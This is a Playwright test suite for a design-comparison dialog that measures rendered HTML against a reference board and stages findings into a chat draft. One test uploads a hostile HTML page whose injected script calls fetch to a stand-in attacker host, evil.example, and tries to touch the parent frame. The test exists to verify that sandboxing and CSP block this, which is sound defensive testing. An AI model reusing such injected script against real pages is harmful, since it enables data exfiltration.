"""Bounded real-browser comparison journeys, without providers or owner state."""
import json
from pathlib import Path

import pytest
from playwright.async_api import async_playwright, expect

STATIC = Path(__file__).resolve().parents[1] / 'dream/gui/static'
SHOTS = Path('artifacts/dream381-compare-ui')
HTML = '''<!doctype html><html><head><style>
body{margin:0;width:400px;height:300px;background:white}
.target{box-sizing:border-box;position:absolute;left:24px;top:24px;width:120px;height:40px;
font:400 20px/24px Arial;color:rgb(20,20,20);background:transparent;padding:0}
</style></head><body><div class="target" data-dream-node-id="title">Welcome</div>
<div class="target" style="top:100px" data-dream-node-id="action">Continue</div></body></html>'''


@pytest.fixture
async def comparison():
    async with async_playwright() as p:
        browser = await p.chromium.launch(args=['--disable-gpu'])
        page = await browser.new_page(viewport={'width': 1440, 'height': 1000})
        page.set_default_timeout(6000)
        errors, requests = [], []
        page.on('pageerror', lambda e: errors.append(str(e)))
        page.on('request', lambda r: requests.append(r.url))
        await page.route('http://comparison.test/**', lambda r: r.fulfill(
            content_type='text/html', body='<button id="origin">Compare</button><textarea id="draft">Existing draft</textarea>'))
        await page.goto('http://comparison.test/')
        await page.add_style_tag(path=str(STATIC / 'design-board.css'))
        await page.add_style_tag(path=str(STATIC / 'design-board-compare.css'))
        await page.add_script_tag(path=str(STATIC / 'design-board-compare.js'))
        await page.evaluate('''html => {
          window.fixture = {html, current:true, failStage:false, staged:[], calls:[], cleanup:null};
          const host=document.createElement('section'); host.className='db-editor';
          const dialog=document.createElement('dialog'); dialog.className='db-task-dialog';
          dialog.setAttribute('aria-label','Compare implementation');
          const heading=document.createElement('div');heading.className='db-task-heading';
          const title=document.createElement('h2');title.textContent='Compare implementation';
          const close=document.createElement('button');close.textContent='Close panel';
          const finish=()=>{fixture.cleanup?.();dialog.close();dialog.remove();document.querySelector('#origin').focus();};
          close.onclick=finish;heading.append(title,close);dialog.append(heading);
          dialog.addEventListener('cancel',e=>{e.preventDefault();finish();});
          const panel=document.createElement('div');panel.className='db-task-content';dialog.append(panel);
          host.append(dialog);document.body.append(host);dialog.showModal();
          const reference=document.createElement('div');reference.className='db-surface';
          reference.style.cssText='position:relative;box-sizing:border-box;display:block;padding:0;width:400px;height:300px;background:white;overflow:hidden';
          for(const [id,text,top] of [['title','Welcome',24],['action','Continue',100]]){
            const n=document.createElement('div');n.dataset.nodeId=id;n.dataset.nodeName=text;n.className='db-object';n.textContent=text;
            n.style.cssText='box-sizing:border-box;position:absolute;left:24px;top:'+top+'px;width:120px;height:40px;font:400 20px/24px Arial;color:rgb(20,20,20);background:transparent;padding:0';reference.append(n);
          }
          const identity={workspace:'/fixture',session_id:'s1',expected_revision:3,artboard_id:'board',breakpoint:'base'};
          fixture.context={panel,reference,identity,artboardTitle:'Welcome screen',isCurrent:()=>fixture.current,onCleanup:fn=>fixture.cleanup=fn,
            request:async(path,payload,signal)=>{
              fixture.calls.push({path,payload});
              if(path==='compare/sources')return {identity,viewport:{width:400,height:300},sources:[{id:'a1',version:2,title:'Welcome app',path:'page.html'}]};
              if(fixture.delay) await new Promise(resolve=>fixture.release=resolve);
              if(fixture.failPrepare)throw Error('Source changed. Select it again.');
              return {identity:fixture.wrongIdentity?{...identity,expected_revision:4}:identity,viewport:{width:400,height:300},html:payload.source.kind==='html'?payload.source.html:fixture.html,warnings:[],source_digest:(fixture.changedDigest?'c':'a').repeat(64),provenance:{kind:payload.source.kind,name:'page.html',rendering:'static HTML rendering'}};
            },
            importImage:async(file)=>{const c=document.createElement('canvas');c.width=200;c.height=150;c.getContext('2d').fillRect(0,0,200,150);const blob=await new Promise(resolve=>c.toBlob(resolve));return {blob,width:200,height:150,sha256:'b'.repeat(64),name:file.name};},
            stage:async(data)=>{if(fixture.failStage)throw Error('Chat is busy. Your findings are kept.');if(!fixture.current)throw Error('Conversation changed');fixture.staged.push({...data,image:!!data.image});document.querySelector('#draft').value+='\\n\\n'+data.text;return true;}
          };
          DreamBoardCompare.open(fixture.context);
        }''', HTML)
        await expect(page.locator('.dbc-status')).to_have_text('Choose an implementation to compare.')
        yield page, errors, requests
        await browser.close()


async def compare(page):
    await page.get_by_label('HTML artifact', exact=True).select_option('0')
    await page.get_by_role('button', name='Compare implementation', exact=True).click()
    await expect(page.locator('.db-task-content')).to_have_attribute('aria-busy', 'false', timeout=15000)
    assert await page.locator('.db-task-error').is_hidden(), await page.locator('.db-task-error').inner_text()
    await expect(page.locator('.dbc-status')).to_contain_text('Comparison ready')


async def test_unselected_artifact_never_prepares_first_source(comparison):
    page, errors, _ = comparison
    await page.get_by_role('button', name='Compare implementation', exact=True).click()
    await expect(page.locator('.db-task-error')).to_contain_text('Choose a registered HTML artifact')
    assert await page.evaluate('fixture.calls.map(c=>c.path)') == ['compare/sources']
    await expect(page.get_by_role('button', name='Add findings to Chat')).to_be_disabled()
    assert errors == []


async def test_matching_real_dom_and_chat_draft_without_board_write(comparison):
    page, errors, _ = comparison
    await compare(page)
    await expect(page.locator('.dbc-summary')).to_contain_text('2/2 layers matched')
    await expect(page.locator('.dbc-summary')).to_contain_text('0 measured differences')
    await page.get_by_label('Comparison notes', exact=True).fill('Keep interactions for separate review.')
    await page.get_by_label('Design layer for note', exact=True).select_option('title')
    await page.get_by_label('Layer review note', exact=True).fill('Confirm this heading in the app.')
    await page.get_by_role('button', name='Add findings to Chat').click()
    await expect(page.locator('.dbc-status')).to_contain_text('Findings added')
    draft = await page.locator('#draft').input_value()
    assert draft.startswith('Existing draft\n\n') and '"expected_revision":3' in draft
    assert 'Confirm this heading' in draft and 'CSS px' in draft
    assert await page.evaluate('fixture.calls.every(c=>c.path.startsWith("compare/"))')
    assert await page.evaluate('fixture.staged.length') == 1
    await page.get_by_role('button', name='Add findings to Chat').click()
    await expect(page.locator('.db-task-error')).to_contain_text('already in the Chat draft')
    assert await page.evaluate('fixture.staged.length') == 1
    assert errors == []


async def test_measured_spacing_typography_unmatched_and_ambiguous(comparison):
    page, errors, _ = comparison
    await page.evaluate('''() => {fixture.html=fixture.html.replace('left:24px','left:40px').replace('20px/24px','28px/24px');}''')
    await compare(page)
    await page.locator('.dbc-finding summary').first.click()
    await expect(page.locator('.dbc-finding').first).to_contain_text('fontSize')
    await expect(page.locator('.dbc-finding').first).to_contain_text('28 CSS px')
    await expect(page.locator('.dbc-finding').first).to_contain_text('40 CSS px')
    await page.evaluate('''() => {fixture.html=fixture.html.replace('data-dream-node-id="action"','data-dream-node-id="title"').replace('Continue','Other');}''')
    await page.get_by_role('button', name='Compare implementation', exact=True).click()
    await expect(page.locator('.dbc-summary')).to_contain_text('0/2 layers matched · 1 unmatched · 1 ambiguous')
    assert errors == []


async def test_uploaded_html_opaque_frame_blocks_scripts_and_external_requests(comparison):
    page, errors, requests = comparison
    intercepted, failed, csp_messages = [], [], []

    async def intercept(route):
        intercepted.append(route.request.url)
        await route.fulfill(body='network boundary fixture')

    await page.route('https://evil.example/**', intercept)
    page.on('requestfailed', lambda r: failed.append({'url': r.url, 'reason': r.failure}))
    page.on('console', lambda m: csp_messages.append(m.text) if 'Content Security Policy' in m.text else None)
    await page.get_by_label('Implementation evidence').select_option('html')
    malicious = HTML.replace('</body>', '<script>parent.fixture.attacked=true;fetch("https://evil.example/leak")</script><img src="https://evil.example/img" onerror="window.attacked=true"><iframe src="https://evil.example/frame"></iframe></body>')
    await page.get_by_label('Implementation file', exact=True).set_input_files({'name': 'app.html', 'mimeType': 'text/html', 'buffer': malicious.encode()})
    await page.get_by_role('button', name='Compare implementation', exact=True).click()
    await expect(page.locator('.dbc-summary')).to_contain_text('2/2 layers matched')
    assert await page.locator('.dbc-canvas iframe').get_attribute('sandbox') == 'allow-scripts'
    assert not await page.evaluate('Boolean(fixture.attacked)')
    attempts = [url for url in requests if 'evil.example' in url]
    assert intercepted == [], 'An external request reached the network interception boundary'
    # Chromium can emit request/requestfailed for a CSP-blocked image without
    # dispatching it to the network. Require observed CSP refusal for each one.
    for url in attempts:
        assert any(item['url'] == url and 'csp' in str(item['reason']).lower() for item in failed), failed
    assert any('img-src' in message for message in csp_messages), csp_messages
    SHOTS.mkdir(parents=True, exist_ok=True)
    (SHOTS / 'network-boundary.json').write_text(json.dumps({'attempts': attempts, 'intercepted': intercepted,
                                                          'failures': failed, 'csp_messages': csp_messages}, indent=2))
    assert errors == []


async def test_screenshot_has_only_visual_evidence_and_preserves_notes_on_stage_failure(comparison):
    page, errors, _ = comparison
    await page.get_by_label('Implementation evidence').select_option('image')
    await page.get_by_label('Implementation file', exact=True).set_input_files({'name': 'capture.png', 'mimeType': 'image/png', 'buffer': b'fixture hook normalizes image'})
    await page.get_by_role('button', name='Compare implementation', exact=True).click()
    await expect(page.locator('.dbc-summary')).to_contain_text('no automatic layout or typography measurements')
    await expect(page.locator('.dbc-warnings')).to_contain_text('dimensions differ')
    await page.get_by_label('Comparison notes', exact=True).fill('Heading appears too large; verify in the app.')
    await page.evaluate('fixture.failStage=true')
    await page.get_by_role('button', name='Add findings to Chat').click()
    await expect(page.locator('.db-task-error')).to_contain_text('Chat is busy')
    await expect(page.get_by_label('Comparison notes', exact=True)).to_have_value('Heading appears too large; verify in the app.')
    await expect(page.locator('#draft')).to_have_value('Existing draft')
    await page.evaluate('fixture.failStage=false')
    await page.get_by_role('button', name='Add findings to Chat').click()
    assert await page.evaluate('fixture.staged[0].image')
    assert 'Screenshot review only' in await page.locator('#draft').input_value()
    assert errors == []


async def test_stale_pending_source_then_workspace_never_adopts_result(comparison):
    page, errors, _ = comparison
    await page.get_by_label('HTML artifact', exact=True).select_option('0')
    await page.get_by_label('Comparison notes', exact=True).fill('Retain this note')
    await page.evaluate('fixture.delay=true')
    await page.get_by_role('button', name='Compare implementation', exact=True).click()
    await page.wait_for_function('typeof fixture.release === "function"')
    await page.get_by_label('Implementation root selector (optional)').fill('#app')
    await page.evaluate('fixture.release()')
    await expect(page.get_by_role('button', name='Add findings to Chat')).to_be_disabled()
    await expect(page.locator('.dbc-summary')).to_be_empty()
    await page.evaluate('fixture.delay=false;fixture.current=false')
    await page.get_by_role('button', name='Compare implementation', exact=True).click()
    await expect(page.locator('.db-task-error')).to_contain_text('conversation changed')
    await expect(page.get_by_label('Comparison notes', exact=True)).to_have_value('Retain this note')
    await expect(page.locator('#draft')).to_have_value('Existing draft')
    assert errors == []


async def test_invalid_root_source_error_and_keyboard_mobile_rendering(comparison):
    page, errors, _ = comparison
    await compare(page)
    await page.get_by_label('Implementation root selector (optional)').fill('[')
    await page.get_by_role('button', name='Compare implementation', exact=True).click()
    await expect(page.locator('.db-task-error')).to_contain_text('not a valid selector')
    await page.get_by_label('Implementation root selector (optional)').fill('')
    await page.evaluate('fixture.failPrepare=true')
    await page.get_by_role('button', name='Compare implementation', exact=True).click()
    await expect(page.locator('.db-task-error')).to_contain_text('Source changed')
    await page.evaluate('fixture.failPrepare=false')
    await page.get_by_role('button', name='Compare implementation', exact=True).click()
    await expect(page.locator('.dbc-status')).to_contain_text('Comparison ready')
    SHOTS.mkdir(parents=True, exist_ok=True)
    await page.screenshot(path=str(SHOTS / 'comparison-wide.png'))
    await page.set_viewport_size({'width': 390, 'height': 844})
    assert await page.locator('.dbc-panes').evaluate('(n)=>getComputedStyle(n).gridTemplateColumns.split(" ").length') == 1
    assert await page.locator('dialog').evaluate('(n)=>n.scrollWidth<=n.clientWidth+1')
    await page.get_by_label('Comparison notes', exact=True).focus()
    await page.keyboard.type('Keyboard review')
    await expect(page.get_by_label('Comparison notes', exact=True)).to_have_value('Keyboard review')
    await page.locator('dialog').evaluate('(n)=>n.scrollTop=0')
    await page.screenshot(path=str(SHOTS / 'comparison-mobile.png'))
    await page.keyboard.press('Escape')
    await expect(page.get_by_role('dialog')).to_have_count(0)
    await expect(page.locator('#origin')).to_be_focused()
    assert errors == []


async def test_unique_text_fallback_and_duplicate_text_is_not_a_match(comparison):
    page, errors, _ = comparison
    await page.evaluate('''() => {fixture.html=fixture.html.replaceAll(/ data-dream-node-id="[^"]*"/g,'');}''')
    await compare(page)
    await expect(page.locator('.dbc-finding').first).to_contain_text('matched by exact text')
    await page.evaluate('''() => {fixture.html=fixture.html.replace('</body>','<p>Welcome</p></body>');}''')
    await page.get_by_role('button', name='Compare implementation', exact=True).click()
    await expect(page.locator('.dbc-summary')).to_contain_text('1 ambiguous')
    assert errors == []


async def test_long_text_prefix_is_not_claimed_as_exact_match(comparison):
    page, errors, _ = comparison
    await page.evaluate('''() => {
      fixture.context.reference.querySelector('[data-node-id="title"]').textContent='a'.repeat(2100)+'design ending';
      fixture.html=fixture.html.replace(' data-dream-node-id="title"','').replace('Welcome','a'.repeat(2100)+'different implementation ending');
    }''')
    await compare(page)
    await expect(page.locator('.dbc-summary')).to_contain_text('1 unmatched')
    assert errors == []


async def test_measurement_probe_inherits_parent_nonce_policy(comparison):
    page, errors, _ = comparison
    console, failures = [], []
    page.on('console', lambda message: console.append(message.text))
    page.on('requestfailed', lambda request: failures.append({'url': request.url, 'reason': request.failure}))
    await page.evaluate('''() => {
      const empty=document.createElement('script');empty.setAttribute('nonce','');document.head.prepend(empty);
      const marker=document.createElement('script');marker.nonce='comparison-fixture-nonce';document.head.append(marker);
      const policy=document.createElement('meta');policy.httpEquiv='Content-Security-Policy';
      policy.content="default-src 'none'; script-src 'nonce-comparison-fixture-nonce'; style-src 'unsafe-inline'; frame-src about:; img-src data: blob:";
      document.head.append(policy);
    }''')
    try:
        await compare(page)
    finally:
        evidence = {'console': console, 'failures': failures, 'errors': errors, 'frames': []}
        evidence['mainWorldProbe'] = await page.evaluate('''() => {
          const probe=document.createElement('script');probe.nonce='comparison-fixture-nonce';
          probe.textContent="window.__nonceInspection={selected:[...document.querySelectorAll('script[nonce]')].map(n=>({nonce:n.nonce,has:n.hasAttribute('nonce'),attribute:n.getAttribute('nonce')})),all:[...document.scripts].map(n=>({nonce:n.nonce,has:n.hasAttribute('nonce'),attribute:n.getAttribute('nonce')}))};";
          document.head.append(probe); return window.__nonceInspection || null;
        }''')
        for frame in page.frames:
            try:
                evidence['frames'].append(await frame.evaluate('''() => ({url:location.href,ready:document.readyState,
                  scripts:[...document.scripts].map(s=>({nonce:s.nonce,has:s.hasAttribute('nonce'),attribute:s.getAttribute('nonce'),length:s.textContent.length})),
                  selectedScripts:[...document.querySelectorAll('script[nonce]')].map(s=>({nonce:s.nonce,has:s.hasAttribute('nonce'),attribute:s.getAttribute('nonce')})),
                  policies:[...document.querySelectorAll('meta[http-equiv="Content-Security-Policy"]')].map(n=>n.content),
                  body:document.body?.innerText.slice(0,250)})'''))
            except Exception as error:
                evidence['frames'].append({'url': frame.url, 'error': str(error)})
        SHOTS.mkdir(parents=True, exist_ok=True)
        (SHOTS / 'parent-csp-diagnostic.json').write_text(json.dumps(evidence, indent=2))
    await expect(page.locator('.dbc-summary')).to_contain_text('2/2 layers matched')
    assert 'nonce-comparison-fixture-nonce' in await page.locator('.dbc-canvas iframe').get_attribute('srcdoc')
    assert errors == []


async def test_wrong_revision_and_late_close_discard_async_result(comparison):
    page, errors, _ = comparison
    await page.evaluate('fixture.wrongIdentity=true')
    await page.get_by_label('HTML artifact', exact=True).select_option('0')
    await page.get_by_role('button', name='Compare implementation', exact=True).click()
    await expect(page.locator('.db-task-error')).to_contain_text('another design or viewport')
    await page.evaluate('fixture.wrongIdentity=false;fixture.delay=true')
    await page.get_by_role('button', name='Compare implementation', exact=True).click()
    await page.wait_for_function('typeof fixture.release === "function"')
    await page.keyboard.press('Escape')
    await page.evaluate('fixture.release()')
    await expect(page.get_by_role('dialog')).to_have_count(0)
    await expect(page.locator('#draft')).to_have_value('Existing draft')
    assert errors == []


async def test_artifact_digest_rechecked_before_staging_preserves_notes(comparison):
    page, errors, _ = comparison
    await compare(page)
    await page.get_by_label('Comparison notes', exact=True).fill('Keep this review')
    await page.evaluate('fixture.changedDigest=true')
    await page.get_by_role('button', name='Add findings to Chat').click()
    await expect(page.locator('.db-task-error')).to_contain_text('source changed since this comparison')
    await expect(page.get_by_label('Comparison notes', exact=True)).to_have_value('Keep this review')
    await expect(page.locator('#draft')).to_have_value('Existing draft')
    await expect(page.locator('.dbc-summary')).to_contain_text('2/2 layers matched')
    await page.get_by_role('button', name='Compare implementation', exact=True).click()
    await expect(page.locator('.dbc-status')).to_contain_text('Comparison ready')
    await page.get_by_role('button', name='Add findings to Chat').click()
    await expect(page.locator('.dbc-status')).to_contain_text('Findings added')
    assert await page.evaluate('fixture.staged.length') == 1
    assert errors == []


async def test_active_css_animation_is_paused_at_the_measured_geometry(comparison):
    page, errors, _ = comparison
    await page.evaluate('''() => {
      fixture.html=fixture.html.replace('</style>', '@keyframes movement{from{left:24px}to{left:160px}} .target{animation:movement .4s linear infinite alternate}</style>');
    }''')
    await compare(page)
    await expect(page.locator('.dbc-warnings')).to_contain_text('active CSS animations paused')
    target = page.frame_locator('.dbc-canvas iframe').locator('[data-dream-node-id="title"]')
    before = await target.evaluate('(n)=>n.getBoundingClientRect().x')
    await target.evaluate('()=>new Promise(resolve=>setTimeout(resolve,650))')
    after = await target.evaluate('(n)=>n.getBoundingClientRect().x')
    assert abs(before - after) < .01
    assert await target.evaluate('()=>document.getAnimations().every(a=>a.playState==="paused")')
    await page.get_by_role('button', name='Add findings to Chat').click()
    staged = await page.evaluate('fixture.staged[0].text')
    findings = json.loads(next(line.removeprefix('Measured findings: ') for line in staged.splitlines() if line.startswith('Measured findings: ')))
    x_difference = next((d for n in findings if n['node_id'] == 'title' for d in n['differences'] if d['property'] == 'x'), None)
    assert abs((x_difference['observed'] if x_difference else 24) - after) <= 1
    assert 'animation behavior is not verified' in staged
    assert errors == []
